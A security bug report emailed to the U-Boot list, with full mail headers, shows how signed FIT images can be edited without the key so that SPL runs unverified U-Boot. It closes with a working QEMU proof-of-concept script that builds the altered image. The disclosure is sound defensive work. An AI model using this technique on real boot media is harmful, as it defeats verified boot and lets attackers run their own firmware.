Received: from smtp3.osuosl.org (smtp3.osuosl.org [140.211.166.136])
	(using TLSv1.3 with cipher TLS_AES_256_GCM_SHA384 (256/256 bits)
	 key-exchange X25519 server-signature ECDSA (prime256v1) server-digest SHA256)
	(No client certificate requested)
	by smtp.subspace.kernel.org (Postfix) with ESMTPS id DA8BC606A335
	for <u-boot@archiver.kernel.org>; Tue, 29 Dec 2026 14:25:13 +0000 (UTC)
Authentication-Results: smtp.subspace.kernel.org;
	dkim=pass (2048-bit key) header.d=lists.u-boot-project.org header.i=@lists.u-boot-project.org header.a=rsa-sha256 header.s=default header.b=TIXz/Y7i;
	dkim=pass (2048-bit key) header.d=gmail.com header.i=@gmail.com header.a=rsa-sha256 header.s=20260707 header.b=i92PDewH
Received: from localhost (localhost [127.0.0.1])
	by smtp3.osuosl.org (Postfix) with ESMTP id B7CAF6072C;
	Tue, 29 Dec 2026 14:25:13 +0000 (UTC)
X-Virus-Scanned: amavis at osuosl.org
Received: from smtp3.osuosl.org ([127.0.0.1])
 by localhost (smtp3.osuosl.org [127.0.0.1]) (amavis, port 10024) with ESMTP
 id xzXuWh4BPWd9; Tue, 29 Dec 2026 14:25:11 +0000 (UTC)
ARC-Filter: OpenARC Filter v1.3.3 smtp3.osuosl.org 287AA60712
Authentication-Results: smtp3.osuosl.org; arc=none smtp.remote-ip=140.211.166.142
ARC-Seal: i=1; d=osuosl.org; s=arc; a=rsa-sha256; cv=none; t=1798554311;
	b=fwQOa6oYIoH2JDfyT67HvmsTiP+yFh51ABjbKTewMjszgO4ZG4atOG+j4VXZEmrAf0T2
	 T76+mkR2Y8hDLnJqPC9NGYc2Vy+iIA2eGLd0sq19wQABQE3V0hsMkI5aHC9L5dcEaGwfE
	 faVseKSeB9grtPcbsBS8jszEXOSBR8V1lEZ1uva7N8RrbC7dcHir02Np2NkZmLK8+hH4W
	 sgg+enEsp+jbTFyqijfky3MRWeUibkujZAlS+Ba1x9osuCuPH0zeIKs0VYwIUBU+6KSUT
	 egMjjsqJePmlJI613FF0IyOTQ/9naWG4Iq8JqgbENXWTROMMFrvfMzu9DcWWb2A6woQ==
ARC-Message-Signature: i=1; d=osuosl.org; s=arc; a=rsa-sha256;
	c=relaxed/relaxed; t=1798554311;
	h=X-Comment:DKIM-Signature:X-Original-To:Delivered-To:Received:
	 Received:X-Virus-Scanned:X-Spam-Flag:X-Spam-Score:X-Spam-Level:
	 X-Spam-Status:Received:ARC-Filter:Received-SPF:Received:Received:
	 DKIM-Signature:X-Google-DKIM-Signature:X-Gm-Message-State:X-Gm-Gg:
	 X-Received:MIME-Version:From:Date:X-Gm-Features:Message-ID:Subject:To:
	 Cc:Content-Type:X-Mailman-Approved-At:X-BeenThere:X-Mailman-Version:
	 Precedence:List-Id:List-Unsubscribe:List-Archive:List-Post:List-Help:
	 List-Subscribe:Errors-To;
	bh=07ebQMs8q1MRERpFPqyRIXGj98ErJrKTkIjYg9Q8dzs=;
	b=UJkHVqwrJDpELnZkldGZ0+LMf129HMGp8vttudn6KUCYmNGgxwxvelXNADFTPCJlqqqr
	 4D/3IHOYkz55WjWIZmrXPLkV7OrlX6JjTaf6RaSsSpHn0FpiO0Mn6hHFUNWrl9Qsx3emQ
	 VjYlO2xM1nBd82z2TS52aaYqJ2R8r1S9j8QMz7FnLCNezOlV+YAM/stSS/cRv8L+GJvQ+
	 bO3pyJqsBzI76DQDbr4YfgHTKkfMmhgCizomAC0TXrFoA5fpa7+tIRfbV30Vp3ze5Qbx2
	 59RpnVPz0sJ0i3AQiB6gVVbzq/E/I77eNZBFhn38DvYPMPdySB7KgevEE6aNLvflBKA==
ARC-Authentication-Results: i=1; smtp3.osuosl.org; 
	dmarc=pass header.from=gmail.com;
	dkim=pass header.d=gmail.com header.i=@gmail.com header.a=rsa-sha256 header.s=20260707 header.b=i92PDewH;
	arc=none smtp.remote-ip=140.211.166.142
X-Comment: SPF check N/A for local connections - client-ip=140.211.166.142; helo=lists1.osuosl.org; envelope-from=u-boot-bounces@lists.u-boot-project.org; receiver=<UNKNOWN> 
DKIM-Signature: v=1; a=rsa-sha256; c=relaxed/relaxed;
	d=lists.u-boot-project.org; s=default; t=1798554311;
	bh=07ebQMs8q1MRERpFPqyRIXGj98ErJrKTkIjYg9Q8dzs=;
	h=From:Date:Subject:To:Cc:List-Id:List-Unsubscribe:List-Archive:
	 List-Post:List-Help:List-Subscribe:From;
	b=TIXz/Y7ioBYYlqf1YQNlcgRBqEZSNaQ4WemQL2AG/YStMD0bHZMVHu0xkEvnC1pTv
	 grTMGcoIWb/PJuqEdgQoXuogeP51Ti+ndFL0X7tUjZS1gqONjKOdg8MSEzh7rJ2bMM
	 9t5ssFjPm9txVjBXJaRoXcGac09ceTbBAw9pLi08w7vlFNcZ4dhUP4gKVFOqyDBqt0
	 iCxFxxrUNJ39UxDO1of/EDM6LxMJg7GgQKG4Y566vsfx2Ca3XqV0G4AT21MpcKzHgI
	 WRG8uWU2NgBXqh68+fR7JmiSrkihuP17wJRUG0/qE0tj/icf4IcPv3GpY9x7gqfDco
	 peL+78BPg5UyA==
Received: from lists1.osuosl.org (lists1.osuosl.org [140.211.166.142])
	by smtp3.osuosl.org (Postfix) with ESMTP id 287AA60712;
	Tue, 29 Dec 2026 14:25:11 +0000 (UTC)
Received: from smtp3.osuosl.org (smtp3.osuosl.org [IPv6:2605:bc80:3010::136])
 by lists1.osuosl.org (Postfix) with ESMTP id 685761A6
 for <u-boot@lists.u-boot-project.org>; Tue, 29 Dec 2026 07:57:41 +0000 (UTC)
Received: from localhost (localhost [127.0.0.1])
 by smtp3.osuosl.org (Postfix) with ESMTP id 4E8C2605FD
 for <u-boot@lists.u-boot-project.org>; Tue, 29 Dec 2026 07:57:41 +0000 (UTC)
X-Virus-Scanned: amavis at osuosl.org
Received: from smtp3.osuosl.org ([127.0.0.1])
 by localhost (smtp3.osuosl.org [127.0.0.1]) (amavis, port 10024) with ESMTP
 id wh4iF3rakIAg for <u-boot@lists.u-boot-project.org>;
 Tue, 29 Dec 2026 07:57:40 +0000 (UTC)
ARC-Filter: OpenARC Filter v1.3.3 smtp3.osuosl.org 56CDF605D2
Authentication-Results: smtp3.osuosl.org; arc=pass header.oldest-pass=0
 smtp.remote-ip="2a00:1450:4864:20::62e"
Received-SPF: Pass (mailfrom) identity=mailfrom;
 client-ip=2a00:1450:4864:20::62e; helo=mail-ej1-x62e.google.com;
 envelope-from=stepanskyigor@gmail.com; receiver=<UNKNOWN> 
Authentication-Results: smtp3.osuosl.org;
 dmarc=pass (p=none dis=none) header.from=gmail.com
Authentication-Results: smtp3.osuosl.org; dkim=pass (2048-bit key,
 unprotected) header.d=gmail.com header.i=@gmail.com header.a=rsa-sha256
 header.s=20260707 header.b=i92PDewH
Received: from mail-ej1-x62e.google.com (mail-ej1-x62e.google.com
 [IPv6:2a00:1450:4864:20::62e])
 by smtp3.osuosl.org (Postfix) with ESMTPS id 56CDF605D2
 for <u-boot@lists.u-boot-project.org>; Tue, 29 Dec 2026 07:57:38 +0000 (UTC)
Received: by mail-ej1-x62e.google.com with SMTP id
 a640c23a62f3a-c567aacc198so870858066b.3
 for <u-boot@lists.u-boot-project.org>; Mon, 28 Dec 2026 23:57:38 -0800 (PST)
DKIM-Signature: v=1; a=rsa-sha256; c=relaxed/relaxed;
 d=gmail.com; s=20260707; t=1798531057; x=1799135857;
 darn=lists.u-boot-project.org; 
 h=content-type:cc:to:subject:message-id:date:from:mime-version:from
 :to:cc:subject:date:message-id:reply-to:content-type;
 bh=07ebQMs8q1MRERpFPqyRIXGj98ErJrKTkIjYg9Q8dzs=;
 b=i92PDewHkiz4PdvgIwcjUIFw3WLV0Ay8nLWa+V33EFAHT/bzPA8sM6kVWn54zHbsBj
 x8ZaSbLyLxuf3/ESYV8XD/r3UUj/upld9QO0ZOJtn4tJL+SN+4ZfUmzq0MOE9SxykJY2
 kW2ogsEvr40vlKATrvcYwWNl5oiMOoUgSdvKPDXH7JdjsMRj9Ta7JSORz15dO6RIBc9D
 oLFNEzmLEeIgnTfvZKR6pkRtQCnD8RsS9K2/8oQOYzCeGzv1yMMt40aJyFtisLP1eUJ1
 2x4cJR8x2NbxcvZvznXZMOmodVnaFic+4G+t9NI+BSvSzQTIDOXnIko8rHchxNxIaptH
 KEZA==
X-Google-DKIM-Signature: v=1; a=rsa-sha256; c=relaxed/relaxed;
 d=1e100.net; s=20260707; t=1798531057; x=1799135857;
 h=content-type:cc:to:subject:message-id:date:from:mime-version
 :x-gm-gg:x-gm-message-state:from:to:cc:subject:date:message-id
 :reply-to:content-type;
 bh=07ebQMs8q1MRERpFPqyRIXGj98ErJrKTkIjYg9Q8dzs=;
 b=TWPttJ6I3Mz/UVFGo0JlwG2J5XCMYlOYrmZrpUlGP+W7i3RJdznmQgHZ5zd4PmdVng
 rHMWoqE7sz4VrVvry3RtPFmt/q4OqS9fF2f5O9KjV/3ex9DcflaXlIZXzk9qY0kZLCst
 41MwqbTmZ3g3+sLZ16FEJ+qP6VDuh0gHhJNB0wiFMJV80q0PpX1tMUg/iFo5ll5oaUOe
 hU4KiMOS2+gXyAy4/m5V+1sbZVOkPphbMByZFL2OBXb4GPG0ANqZXKW2lbIQSYQR8nfs
 zVdLUZmBjbOFGta1+wp8DKZqZxO2hBZeKQ4u3Q06S0MJO/Tc2pKwVqZQpMuuuntHp8E5
 Tawg==
X-Gm-Message-State: AB4q+uGfsmMwwzlyK11qf20ywEzYCt5SzsUgL0n3uW2t+8Ple1yhfW2D
 +/gl2ZYjW4Nqq2saeBkEAhiwEjU3GuUmY9A2yvfBSrh/eJ+3QYSWbCWOT/YqhcBP78sqTNErs51
 oTMDBk5GOuPjI+5cfQzFa2my2Ry1qiJPa0wn6/I0=
X-Gm-Gg: AZFdTZe5S0qnJ1f4wzOOvZIg3PRrYdRp/w8ZHvRlHCd7AjceiBlp88UmAPInLL56nzH
 tMQOqjkIVd95H1vM0oFbXvyKfzgELcHNee0GtDYIS8x1+S6ngEh/F2o8rxREx2lJEVY89jjbCU6
 mPAMvH1bpM1e7LqEWEqI2cR2PNH0GVBYC/WBWI3U0F7k+P/LdCrcgcoiT8NGO2M4iXRJkXrvMaf
 jpBWRV61juRuWDOikuw7pGWi0Z8EFMz4Uq4RsGQPcPevb5hdUO4xU+rnZ3u9gmu/BwK0klwxlJI
 jDc8Tl6IFkxMvi3a+ncIJy+pk9IORtkzsSv5vAyXu9Wib4eeH9Q6lsg+0TH6ay5FOVNN/cxZI8J
 RLPxOCJrCgkVaEKV4ze/3Xm8XTTiZUKYIlNaQ0S46uKoXmq4ifHeATiDWQslAkxT/eR5MC9h1ax
 TwnQJCQl2jEAg=
X-Received: by 2002:a17:906:a49c:b0:c50:4b6e:329 with SMTP id
 a640c23a62f3a-c59ea7be6a2mr1317376366b.15.1798531056427; Mon, 28 Dec 2026
 23:57:36 -0800 (PST)
X-Archived-By: <archiver.kernel.org>
MIME-Version: 1.0
From: Igor Stepansky <stepanskyigor@gmail.com>
Date: Tue, 29 Dec 2026 09:57:22 +0200
X-Gm-Features: Aa3M54oCOEGDPGj6zqH6suA3i9MyxES17wMx3kjAAQRC1pIvPJFQOTDPg8hr6cY
Message-ID: <CAPyubtyat=vW8ZryzQX1g6_XutnncxS+gG4MWEwvrowZAkD5Nw@mail.gmail.com>
Subject: [BUG] spl: fit: v2027.01-rc5 runs unverified U-Boot from a signed FIT
To: u-boot@lists.u-boot-project.org
Cc: trini@konsulko.com, alchark@flipper.net, mkorpershoek@kernel.org
Content-Type: multipart/alternative; boundary="000000000000bc65d20663c124f1"
X-Mailman-Approved-At: Tue, 29 Dec 2026 14:24:56 +0000
X-BeenThere: u-boot@lists.u-boot-project.org
X-Mailman-Version: 2.1.30
Precedence: list
List-Id: U-Boot discussion <u-boot.lists.u-boot-project.org>
List-Archive: <http://lists.u-boot-project.org/pipermail/u-boot/>
List-Post: <mailto:u-boot@lists.u-boot-project.org>
List-Help: <mailto:u-boot-request@lists.u-boot-project.org?subject=help>
List-Subscribe: <https://lists.u-boot-project.org/mailman/listinfo/u-boot>,
 <mailto:u-boot-request@lists.u-boot-project.org?subject=subscribe>
X-Spam-Status: No, score=-0.0 required=3.0 tests=BAYES_00,DKIM_SIGNED,
	DKIM_VALID,DKIM_VALID_AU,DKIM_VALID_EF,FREEMAIL_FORGED_FROMDOMAIN,
	FREEMAIL_FROM,HEADER_FROM_DIFFERENT_DOMAINS,HTML_MESSAGE,
	MAILING_LIST_MULTI,SPF_HELO_PASS,T_PDS_OTHER_BAD_TLD autolearn=no
	autolearn_force=no version=4.0.1
X-Spam-Checker-Version: SpamAssassin 4.0.1 (2024-03-26) on
	aws-us-west-2-korg-listserv-alma10-1

--000000000000bc65d20663c124f1
Content-Type: text/plain; charset="UTF-8"

Hi all,

This is a security bug report for the SPL simple FIT loader. Tom asked
me to follow the process in doc/develop/security.rst. A script that
reproduces the problem in QEMU is at the end of this mail.


SUMMARY

With CONFIG_SPL_FIT_SIGNATURE and a required configuration key, SPL can
run a U-Boot proper that it never verified. The attacker needs write
access to the boot medium, but no key.

Affected: v2027.01-rc1 to rc5, and main at af98660d59.
Reproduced on: rc5 and main, unmodified evb-ast2600_defconfig, QEMU.
Not tested on real hardware.


CAUSE (common/spl/spl_fit.c)

1. data-size is not covered by the configuration signature. In
   load_simple_fit(), an external-data image with data-size = 0 returns
   success before its hash is checked.
2. Since b152f193f ("spl: fit: Fill in the image descriptor when
   skipping a zero-size image") the skipped image still reports its load
   address and entry point, with size 0.
3. spl_fit_append_fdt() places the FDT directly after the firmware. With
   size 0 that is the load address of the firmware itself. The data is
   read there before its hash is checked.
4. The FDT hash check fails, but spl_load_simple_fit() ignores the error
   for U-Boot images. SPL then jumps to the unverified data.


STEPS

  git checkout v2027.01-rc5
  make O=out evb-ast2600_defconfig
  make O=out CROSS_COMPILE=arm-linux-gnueabihf- -j4
  sh repro.sh out

It needs qemu-system-arm, dtc (with fdtget, fdtput, fdtdump) and openssl.
The script does this:

1. Creates a key and signs a FIT with the mkimage of the build
   (external data, required = "conf" in the SPL control FDT).
2. Edits a copy without the key:
     /images/u-boot  data-size becomes 0
     /images/fdt-1   data-size becomes the size of the new data
     /images/fdt-1   data becomes a U-Boot binary with one banner
                     character changed, followed by a device tree with
                     model = "MARKER"
3. Boots the signed FIT, a control and the edited FIT.

Before the new FDT data only 6 bytes of the file change, in the two
data-size values. The signature and all hash values stay the same.


RESULT

Signed FIT, untouched. It boots:

  ## Checking hash(es) for config conf-1 ... sha256,rsa2048:dev+ OK
  ## Checking hash(es) for Image u-boot ... sha256+ OK
  ## Checking hash(es) for Image fdt-1 ... sha256+ OK
  U-Boot 2027.01-rc5
  Model: Aspeed BMC

Control: the changed binary in place of the signed firmware. Refused:

  ## Checking hash(es) for config conf-1 ... sha256,rsa2048:dev+ OK
  ## Checking hash(es) for Image u-boot ... sha256 error!
  Bad hash value for 'hash-1' hash node in 'u-boot' image node
  ### ERROR ### Please RESET the board ###

Edited FIT. The same changed binary runs:

  ## Checking hash(es) for config conf-1 ... sha256,rsa2048:dev+ OK
  load_simple_fit: Skip load 'u-boot': image size is 0!
  ## Checking hash(es) for Image fdt-1 ... sha256 error!
  Bad hash value for 'hash-1' hash node in 'fdt-1' image node
  X-Boot 2027.01-rc5
  Model: MARKER

(build dates removed from the banner lines)


IMPACT

Verified boot from SPL to U-Boot proper is bypassed. Whoever can write
the boot medium runs their own code in place of U-Boot proper, before
all later checks. The control FDT is replaced too, and with it the keys
that U-Boot proper uses to verify the next stage.

The zero-size return itself exists since v2022.04 (6d99f866952b). On
v2026.10 the edited FIT ends in an SPL restart loop instead, because the
skipped image has no load address there.


WHAT IS NEEDED

1. 088e6f84b ("spl: fit: reject failures loading an explicitly requested
   FDT") from next. It is not in main. It stops the case above.
2. The hash of a zero-size image has to be checked before the image is
   accepted. This is still missing on main and on next.

With both changes on main, the edited FIT is refused and the signed FIT
still boots.

Could this be fixed before v2027.01 on 4 January?

I am not sending a patch. The diff in my first mail to Tom was written
with AI help, so please disregard it. The script below was also written
with AI help. I can test any fix. I have requested a CVE ID and will
post it here when I have it.

Reported-by: Igor Stepansky <stepanskyigor@gmail.com>

Regards,
Igor Stepansky
OX Security


======== repro.sh ========
#!/bin/sh
# usage: sh repro.sh <build directory of evb-ast2600_defconfig>
set -e
export LC_ALL=C
O=$(realpath "$1"); W=$(mktemp -d); cd "$W"; mkdir k

# 1. key, images and a correctly signed FIT with external data
openssl genpkey -algorithm RSA -pkeyopt rsa_keygen_bits:2048 \
  -out k/dev.key 2>/dev/null
openssl req -batch -new -x509 -key k/dev.key -out k/dev.crt
cp "$O/u-boot-nodtb.bin" fw.bin
cp "$O/u-boot.dtb" good.dtb
cat > f.its <<'ITS'
/dts-v1/;
/ {
 description = "repro"; #address-cells = <1>;
 images {
  u-boot {
   description = "u-boot"; data = /incbin/("fw.bin");
   type = "firmware"; os = "u-boot"; arch = "arm";
   compression = "none"; load = <0x80000000>;
   entry = <0x80000000>; hash-1 { algo = "sha256"; };
  };
  fdt-1 {
   description = "fdt"; data = /incbin/("good.dtb");
   type = "flat_dt"; arch = "arm";
   compression = "none"; hash-1 { algo = "sha256"; };
  };
 };
 configurations {
  default = "conf-1";
  conf-1 {
   description = "ast2600-evb"; firmware = "u-boot";
   fdt = "fdt-1";
   signature {
    algo = "sha256,rsa2048"; key-name-hint = "dev";
    sign-images = "firmware", "fdt";
   };
  };
 };
};
ITS
dtc -q -I dtb -O dtb -p 3000 -o spl.dtb "$O/spl/u-boot-spl.dtb"
"$O/tools/mkimage" -D "-I dts -O dtb -p 2000" -E -k k \
  -K spl.dtb -r -f f.its signed.fit >/dev/null 2>&1
echo "required = $(fdtget spl.dtb /signature/key-dev required)"

# 2. markers: one banner character, and the model string
sed 's/U-Boot 20/X-Boot 20/' fw.bin > fw2.bin
cp good.dtb mark.dtb
fdtput -t s mark.dtb / model MARKER

# 3. edits WITHOUT the key
S=$(fdtget -t u signed.fit /images/fdt-1 data-offset)
T=$(fdtdump signed.fit 2>/dev/null |
  sed -n 's/.*totalsize:.*(\([0-9]*\)).*/\1/p')
B=$(( (T + 3) / 4 * 4 ))
F=$(fdtget -t u signed.fit /images/u-boot data-offset)
# control: the marked binary in place of the signed firmware
cp signed.fit control.fit
dd if=fw2.bin of=control.fit bs=1 seek=$((B + F)) \
  conv=notrunc 2>/dev/null
# bypass: firmware size 0, marked binary in the "fdt" image
cat fw2.bin mark.dtb > new
head -c $T signed.fit > head
fdtput -t u head /images/u-boot data-size 0
fdtput -t u head /images/fdt-1 data-size $(stat -c %s new)
# fdtput drops trailing padding: restore length and totalsize
truncate -s $T head
dd if=signed.fit of=head bs=1 skip=4 seek=4 count=4 \
  conv=notrunc 2>/dev/null
{ cat head; tail -c +$((T + 1)) signed.fit |
  head -c $((B + S - T)); cat new; } > bypass.fit
echo "bytes changed before the new fdt data:" \
  $(cmp -l -n $((B + S)) signed.fit bypass.fit | wc -l)

# 4. boot: SPL at 0, FIT at 0x10000
boot() {
  echo; echo "=== $1"
  cat "$O/spl/u-boot-spl-nodtb.bin" spl.dtb > flash
  truncate -s 65536 flash; cat "$1" >> flash
  truncate -s 64M flash
  timeout 25 qemu-system-arm -M ast2600-evb -m 1G -nographic \
    -net none -no-reboot -drive file=flash,format=raw,if=mtd \
    </dev/null 2>/dev/null | tr -d '\r' |
    grep -aE 'Checking|Skip|Bad hash|ERROR|-Boot 20|Model' || true
}
boot signed.fit; boot control.fit; boot bypass.fit
rm -r "$W"
======== end of repro.sh ========

--000000000000bc65d20663c124f1
Content-Type: text/html; charset="UTF-8"
Content-Transfer-Encoding: quoted-printable

<div dir=3D"ltr"><pre id=3D"gmail-mail" style=3D"font-style:normal;font-var=
iant:normal;font-size-adjust:none;font-kerning:auto;font-feature-settings:n=
ormal;font-stretch:normal;font-size:12.5px;line-height:1.45;font-family:Con=
solas,Menlo,&quot;Courier New&quot;,monospace;margin:0px;overflow-x:auto;co=
lor:rgb(31,35,40)">Hi all,

This is a security bug report for the SPL simple FIT loader. Tom asked
me to follow the process in doc/develop/security.rst. A script that
reproduces the problem in QEMU is at the end of this mail.


SUMMARY

With CONFIG_SPL_FIT_SIGNATURE and a required configuration key, SPL can
run a U-Boot proper that it never verified. The attacker needs write
access to the boot medium, but no key.

Affected: v2027.01-rc1 to rc5, and main at af98660d59.
Reproduced on: rc5 and main, unmodified evb-ast2600_defconfig, QEMU.
Not tested on real hardware.


CAUSE (common/spl/spl_fit.c)

1. data-size is not covered by the configuration signature. In
   load_simple_fit(), an external-data image with data-size =3D 0 returns
   success before its hash is checked.
2. Since b152f193f (&quot;spl: fit: Fill in the image descriptor when
   skipping a zero-size image&quot;) the skipped image still reports its lo=
ad
   address and entry point, with size 0.
3. spl_fit_append_fdt() places the FDT directly after the firmware. With
   size 0 that is the load address of the firmware itself. The data is
   read there before its hash is checked.
4. The FDT hash check fails, but spl_load_simple_fit() ignores the error
   for U-Boot images. SPL then jumps to the unverified data.


STEPS

  git checkout v2027.01-rc5
  make O=3Dout evb-ast2600_defconfig
  make O=3Dout CROSS_COMPILE=3Darm-linux-gnueabihf- -j4
  sh repro.sh out

It needs qemu-system-arm, dtc (with fdtget, fdtput, fdtdump) and openssl.
The script does this:

1. Creates a key and signs a FIT with the mkimage of the build
   (external data, required =3D &quot;conf&quot; in the SPL control FDT).
2. Edits a copy without the key:
     /images/u-boot  data-size becomes 0
     /images/fdt-1   data-size becomes the size of the new data
     /images/fdt-1   data becomes a U-Boot binary with one banner
                     character changed, followed by a device tree with
                     model =3D &quot;MARKER&quot;
3. Boots the signed FIT, a control and the edited FIT.

Before the new FDT data only 6 bytes of the file change, in the two
data-size values. The signature and all hash values stay the same.


RESULT

Signed FIT, untouched. It boots:

  ## Checking hash(es) for config conf-1 ... sha256,rsa2048:dev+ OK
  ## Checking hash(es) for Image u-boot ... sha256+ OK
  ## Checking hash(es) for Image fdt-1 ... sha256+ OK
  U-Boot 2027.01-rc5
  Model: Aspeed BMC

Control: the changed binary in place of the signed firmware. Refused:

  ## Checking hash(es) for config conf-1 ... sha256,rsa2048:dev+ OK
  ## Checking hash(es) for Image u-boot ... sha256 error!
  Bad hash value for &#39;hash-1&#39; hash node in &#39;u-boot&#39; image n=
ode
  ### ERROR ### Please RESET the board ###

Edited FIT. The same changed binary runs:

  ## Checking hash(es) for config conf-1 ... sha256,rsa2048:dev+ OK
  load_simple_fit: Skip load &#39;u-boot&#39;: image size is 0!
  ## Checking hash(es) for Image fdt-1 ... sha256 error!
  Bad hash value for &#39;hash-1&#39; hash node in &#39;fdt-1&#39; image no=
de
  X-Boot 2027.01-rc5
  Model: MARKER

(build dates removed from the banner lines)


IMPACT

Verified boot from SPL to U-Boot proper is bypassed. Whoever can write
the boot medium runs their own code in place of U-Boot proper, before
all later checks. The control FDT is replaced too, and with it the keys
that U-Boot proper uses to verify the next stage.

The zero-size return itself exists since v2022.04 (6d99f866952b). On
v2026.10 the edited FIT ends in an SPL restart loop instead, because the
skipped image has no load address there.


WHAT IS NEEDED

1. 088e6f84b (&quot;spl: fit: reject failures loading an explicitly request=
ed
   FDT&quot;) from next. It is not in main. It stops the case above.
2. The hash of a zero-size image has to be checked before the image is
   accepted. This is still missing on main and on next.

With both changes on main, the edited FIT is refused and the signed FIT
still boots.

Could this be fixed before v2027.01 on 4 January?

I am not sending a patch. The diff in my first mail to Tom was written
with AI help, so please disregard it. The script below was also written
with AI help. I can test any fix. I have requested a CVE ID and will
post it here when I have it.

Reported-by: Igor Stepansky &lt;<a href=3D"mailto:stepanskyigor@gmail.com">=
stepanskyigor@gmail.com</a>&gt;

Regards,
Igor Stepansky
OX Security


=3D=3D=3D=3D=3D=3D=3D=3D repro.sh =3D=3D=3D=3D=3D=3D=3D=3D
#!/bin/sh
# usage: sh repro.sh &lt;build directory of evb-ast2600_defconfig&gt;
set -e
export LC_ALL=3DC
O=3D$(realpath &quot;$1&quot;); W=3D$(mktemp -d); cd &quot;$W&quot;; mkdir =
k

# 1. key, images and a correctly signed FIT with external data
openssl genpkey -algorithm RSA -pkeyopt rsa_keygen_bits:2048 \
  -out k/dev.key 2&gt;/dev/null
openssl req -batch -new -x509 -key k/dev.key -out k/dev.crt
cp &quot;$O/u-boot-nodtb.bin&quot; fw.bin
cp &quot;$O/u-boot.dtb&quot; good.dtb
cat &gt; f.its &lt;&lt;&#39;ITS&#39;
/dts-v1/;
/ {
 description =3D &quot;repro&quot;; #address-cells =3D &lt;1&gt;;
 images {
  u-boot {
   description =3D &quot;u-boot&quot;; data =3D /incbin/(&quot;fw.bin&quot;=
);
   type =3D &quot;firmware&quot;; os =3D &quot;u-boot&quot;; arch =3D &quot=
;arm&quot;;
   compression =3D &quot;none&quot;; load =3D &lt;0x80000000&gt;;
   entry =3D &lt;0x80000000&gt;; hash-1 { algo =3D &quot;sha256&quot;; };
  };
  fdt-1 {
   description =3D &quot;fdt&quot;; data =3D /incbin/(&quot;good.dtb&quot;)=
;
   type =3D &quot;flat_dt&quot;; arch =3D &quot;arm&quot;;
   compression =3D &quot;none&quot;; hash-1 { algo =3D &quot;sha256&quot;; =
};
  };
 };
 configurations {
  default =3D &quot;conf-1&quot;;
  conf-1 {
   description =3D &quot;ast2600-evb&quot;; firmware =3D &quot;u-boot&quot;=
;
   fdt =3D &quot;fdt-1&quot;;
   signature {
    algo =3D &quot;sha256,rsa2048&quot;; key-name-hint =3D &quot;dev&quot;;
    sign-images =3D &quot;firmware&quot;, &quot;fdt&quot;;
   };
  };
 };
};
ITS
dtc -q -I dtb -O dtb -p 3000 -o spl.dtb &quot;$O/spl/u-boot-spl.dtb&quot;
&quot;$O/tools/mkimage&quot; -D &quot;-I dts -O dtb -p 2000&quot; -E -k k \
  -K spl.dtb -r -f f.its signed.fit &gt;/dev/null 2&gt;&amp;1
echo &quot;required =3D $(fdtget spl.dtb /signature/key-dev required)&quot;

# 2. markers: one banner character, and the model string
sed &#39;s/U-Boot 20/X-Boot 20/&#39; fw.bin &gt; fw2.bin
cp good.dtb mark.dtb
fdtput -t s mark.dtb / model MARKER

# 3. edits WITHOUT the key
S=3D$(fdtget -t u signed.fit /images/fdt-1 data-offset)
T=3D$(fdtdump signed.fit 2&gt;/dev/null |
  sed -n &#39;s/.*totalsize:.*(\([0-9]*\)).*/\1/p&#39;)
B=3D$(( (T + 3) / 4 * 4 ))
F=3D$(fdtget -t u signed.fit /images/u-boot data-offset)
# control: the marked binary in place of the signed firmware
cp signed.fit control.fit
dd if=3Dfw2.bin of=3Dcontrol.fit bs=3D1 seek=3D$((B + F)) \
  conv=3Dnotrunc 2&gt;/dev/null
# bypass: firmware size 0, marked binary in the &quot;fdt&quot; image
cat fw2.bin mark.dtb &gt; new
head -c $T signed.fit &gt; head
fdtput -t u head /images/u-boot data-size 0
fdtput -t u head /images/fdt-1 data-size $(stat -c %s new)
# fdtput drops trailing padding: restore length and totalsize
truncate -s $T head
dd if=3Dsigned.fit of=3Dhead bs=3D1 skip=3D4 seek=3D4 count=3D4 \
  conv=3Dnotrunc 2&gt;/dev/null
{ cat head; tail -c +$((T + 1)) signed.fit |
  head -c $((B + S - T)); cat new; } &gt; bypass.fit
echo &quot;bytes changed before the new fdt data:&quot; \
  $(cmp -l -n $((B + S)) signed.fit bypass.fit | wc -l)

# 4. boot: SPL at 0, FIT at 0x10000
boot() {
  echo; echo &quot;=3D=3D=3D $1&quot;
  cat &quot;$O/spl/u-boot-spl-nodtb.bin&quot; spl.dtb &gt; flash
  truncate -s 65536 flash; cat &quot;$1&quot; &gt;&gt; flash
  truncate -s 64M flash
  timeout 25 qemu-system-arm -M ast2600-evb -m 1G -nographic \
    -net none -no-reboot -drive file=3Dflash,format=3Draw,if=3Dmtd \
    &lt;/dev/null 2&gt;/dev/null | tr -d &#39;\r&#39; |
    grep -aE &#39;Checking|Skip|Bad hash|ERROR|-Boot 20|Model&#39; || true
}
boot signed.fit; boot control.fit; boot bypass.fit
rm -r &quot;$W&quot;
=3D=3D=3D=3D=3D=3D=3D=3D end of repro.sh =3D=3D=3D=3D=3D=3D=3D=3D</pre></di=
v>

--000000000000bc65d20663c124f1--
